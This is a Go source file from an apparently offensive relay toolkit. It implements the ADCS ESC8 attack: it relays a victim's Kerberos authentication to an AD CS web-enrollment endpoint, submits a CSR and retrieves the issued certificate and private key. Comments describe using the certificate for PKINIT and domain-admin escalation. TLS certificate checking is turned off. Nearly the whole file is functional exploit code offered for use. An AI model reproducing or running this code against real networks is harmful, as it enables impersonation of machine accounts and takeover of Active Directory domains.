package relay

import (
	"bytes"
	"crypto/rand"
	"crypto/rsa"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/base64"
	"encoding/pem"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"sync"
	"time"
)

// ADCS ESC8 relay leg — relay the victim's authentication to the AD CS HTTP
// enrollment endpoint (/certsrv), which accepts Negotiate (Kerberos/NTLM) and,
// if it lacks EPA, issues a certificate for the relayed identity. With a machine
// account relayed against a client-auth template, the operator gets a cert they
// can PKINIT with (→ TGT → UnPAC-the-hash), the classic ESC8 → DA path.
//
// HONESTY:
//   - VERIFIABLE (KAT, against an httptest fake certsrv): the CSR generation, the
//     certfnsh.asp form body, the Negotiate header, the ReqID scrape, and the
//     certnew.cer retrieval/parse.
//   - REST-GAP (needs a real CA + coerced victim): a live certsrv accepting the
//     relayed Negotiate bind — requires EPA (Extended Protection for
//     Authentication) NOT enforced on the enrollment vdir, the HTTP analogue of
//     LDAP channel binding. The auth is one-shot (a single AP-REQ), so a CA that
//     renegotiates/multi-legs the Negotiate handshake is out of reach here.

// ESC8Result carries the issued certificate + the private key the operator uses
// to PKINIT. The private key never leaves this process.
type ESC8Result struct {
	CertPEM       string
	PrivateKeyPEM string
	RequestID     int
}

// HTTPDoer is the minimal http.Client surface, injectable for tests.
type HTTPDoer interface {
	Do(*http.Request) (*http.Response, error)
}

// ESC8Target relays a Kerberos AP-REQ to an AD CS web-enrollment endpoint.
type ESC8Target struct {
	base     string // e.g. http://ca.corp.local/certsrv  (no trailing slash)
	template string // certificate template, e.g. "Machine" or "User"
	subject  string // CSR subject CN (optional; CA may override for machine tmpl)
	doer     HTTPDoer
	log      Logf

	mu     sync.Mutex
	priv   *rsa.PrivateKey
	result *ESC8Result
}

// ESC8Option configures an ESC8Target.
type ESC8Option func(*ESC8Target)

// WithESC8Doer injects a custom HTTP client (tests / pivoted dialing).
func WithESC8Doer(d HTTPDoer) ESC8Option {
	return func(t *ESC8Target) { t.doer = d }
}

// WithESC8Subject sets the CSR subject CN.
func WithESC8Subject(cn string) ESC8Option {
	return func(t *ESC8Target) { t.subject = cn }
}

// WithESC8Log sets the logger used to report the enrollment outcome.
func WithESC8Log(l Logf) ESC8Option {
	return func(t *ESC8Target) {
		if l != nil {
			t.log = l
		}
	}
}

// NewESC8Target builds an ADCS web-enrollment relay target. caURL is the certsrv
// base (http[s]://host/certsrv). template is the certificate template to request.
func NewESC8Target(caURL, template string, opts ...ESC8Option) (*ESC8Target, error) {
	caURL = strings.TrimRight(strings.TrimSpace(caURL), "/")
	if caURL == "" {
		return nil, fmt.Errorf("relay: ESC8 needs a certsrv URL (http[s]://host/certsrv)")
	}
	if !strings.HasPrefix(strings.ToLower(caURL), "http://") && !strings.HasPrefix(strings.ToLower(caURL), "https://") {
		return nil, fmt.Errorf("relay: ESC8 URL must be http(s)")
	}
	if strings.TrimSpace(template) == "" {
		template = "Machine"
	}
	t := &ESC8Target{
		base:     caURL,
		template: template,
		log:      func(string, ...any) {},
	}
	for _, o := range opts {
		o(t)
	}
	if t.doer == nil {
		// Internal CAs commonly present private-CA certs; no pinning (rest-gap).
		t.doer = &http.Client{
			Timeout:   30 * time.Second,
			Transport: &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}},
		}
	}
	return t, nil
}

// buildCSR generates a fresh RSA-2048 key + a PEM CSR for the subject.
func (t *ESC8Target) buildCSR() (csrPEM string, err error) {
	t.priv, err = rsa.GenerateKey(rand.Reader, 2048)
	if err != nil {
		return "", fmt.Errorf("relay: ESC8 keygen: %w", err)
	}
	cn := t.subject
	if cn == "" {
		cn = "relay"
	}
	der, err := x509.CreateCertificateRequest(rand.Reader, &x509.CertificateRequest{
		Subject: pkix.Name{CommonName: cn},
	}, t.priv)
	if err != nil {
		return "", fmt.Errorf("relay: ESC8 CSR: %w", err)
	}
	return string(pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE REQUEST", Bytes: der})), nil
}

// enrollBody builds the certfnsh.asp form body carrying the CSR and template.
func enrollBody(csrPEM, template string) string {
	form := url.Values{}
	form.Set("Mode", "newreq")
	form.Set("CertRequest", csrPEM)
	form.Set("CertAttrib", "CertificateTemplate:"+template)
	form.Set("TargetStoreFlags", "0")
	form.Set("SaveCert", "yes")
	form.Set("ThumbPrint", "")
	return form.Encode()
}

var reqIDRE = regexp.MustCompile(`certnew\.cer\?ReqID=([0-9]+)`)

// parseReqID scrapes the issued request ID from the certfnsh.asp response.
func parseReqID(body string) (int, error) {
	m := reqIDRE.FindStringSubmatch(body)
	if m == nil {
		// certsrv echoes the denial reason inline; surface a short hint.
		if strings.Contains(strings.ToLower(body), "denied") {
			return 0, fmt.Errorf("certsrv denied the request (template permissions / EPA?)")
		}
		return 0, fmt.Errorf("no ReqID in certsrv response (enrollment did not succeed)")
	}
	id := 0
	for _, c := range m[1] {
		id = id*10 + int(c-'0')
	}
	return id, nil
}

// parseIssuedCert normalises the certnew.cer body to a PEM certificate, whether
// the CA returned PEM, DER, or base64 (Enc=b64).
func parseIssuedCert(body []byte) (string, error) {
	if bytes.Contains(body, []byte("BEGIN CERTIFICATE")) {
		return string(body), nil
	}
	// base64 (possibly with headers/whitespace) → DER → PEM
	clean := strings.Map(func(r rune) rune {
		if r == '\n' || r == '\r' || r == ' ' || r == '\t' {
			return -1
		}
		return r
	}, string(body))
	der, err := base64.StdEncoding.DecodeString(clean)
	if err != nil || len(der) == 0 {
		return "", fmt.Errorf("relay: ESC8 cannot decode issued cert")
	}
	if _, err := x509.ParseCertificate(der); err != nil {
		return "", fmt.Errorf("relay: ESC8 issued cert not a valid certificate: %w", err)
	}
	return string(pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: der})), nil
}

// negotiateHeader base64-encodes the SPNEGO(Kerberos) token for the HTTP
// Authorization: Negotiate header.
func negotiateHeader(spnego []byte) string {
	return "Negotiate " + base64.StdEncoding.EncodeToString(spnego)
}

// RelayAPReq implements KerberosTarget: enrol a certificate at the CA using the
// victim's relayed AP-REQ, then retrieve the issued cert.
func (t *ESC8Target) RelayAPReq(gssToken []byte) error {
	t.mu.Lock()
	defer t.mu.Unlock()
	if t.result != nil {
		return fmt.Errorf("relay: ESC8 target already used (one-shot)")
	}
	spnego, err := spnegoClientInitKerberos(gssToken)
	if err != nil {
		return err
	}
	csrPEM, err := t.buildCSR()
	if err != nil {
		return err
	}

	// POST the CSR to certfnsh.asp with the relayed Negotiate credential.
	req, err := http.NewRequest(http.MethodPost, t.base+"/certfnsh.asp", strings.NewReader(enrollBody(csrPEM, t.template)))
	if err != nil {
		return fmt.Errorf("relay: ESC8 build request: %w", err)
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("Authorization", negotiateHeader(spnego))
	resp, err := t.doer.Do(req)
	if err != nil {
		return fmt.Errorf("relay: ESC8 enroll: %w", err)
	}
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	resp.Body.Close()
	if resp.StatusCode == http.StatusUnauthorized {
		return fmt.Errorf("relay: ESC8 certsrv rejected Negotiate (401 — EPA may be enforced on the enrollment vdir)")
	}
	reqID, err := parseReqID(string(body))
	if err != nil {
		return fmt.Errorf("relay: ESC8: %w", err)
	}

	// Retrieve the issued certificate.
	certReq, err := http.NewRequest(http.MethodGet, fmt.Sprintf("%s/certnew.cer?ReqID=%d&Enc=b64", t.base, reqID), nil)
	if err != nil {
		return fmt.Errorf("relay: ESC8 build cert request: %w", err)
	}
	certReq.Header.Set("Authorization", negotiateHeader(spnego))
	cresp, err := t.doer.Do(certReq)
	if err != nil {
		return fmt.Errorf("relay: ESC8 fetch cert: %w", err)
	}
	cbody, _ := io.ReadAll(io.LimitReader(cresp.Body, 1<<20))
	cresp.Body.Close()
	certPEM, err := parseIssuedCert(cbody)
	if err != nil {
		return err
	}

	keyDER, err := x509.MarshalPKCS8PrivateKey(t.priv)
	if err != nil {
		return fmt.Errorf("relay: ESC8 marshal key: %w", err)
	}
	t.result = &ESC8Result{
		CertPEM:       certPEM,
		PrivateKeyPEM: string(pem.EncodeToMemory(&pem.Block{Type: "PRIVATE KEY", Bytes: keyDER})),
		RequestID:     reqID,
	}
	t.log("relay/esc8: certificate issued (ReqID %d) for template %q — PKINIT with the emitted key", reqID, t.template)
	return nil
}

// Result returns the issued certificate + key after a successful RelayAPReq.
func (t *ESC8Target) Result() *ESC8Result {
	t.mu.Lock()
	defer t.mu.Unlock()
	return t.result
}

// Close implements KerberosTarget. The HTTP target holds no persistent conn.
func (t *ESC8Target) Close() error { return nil }
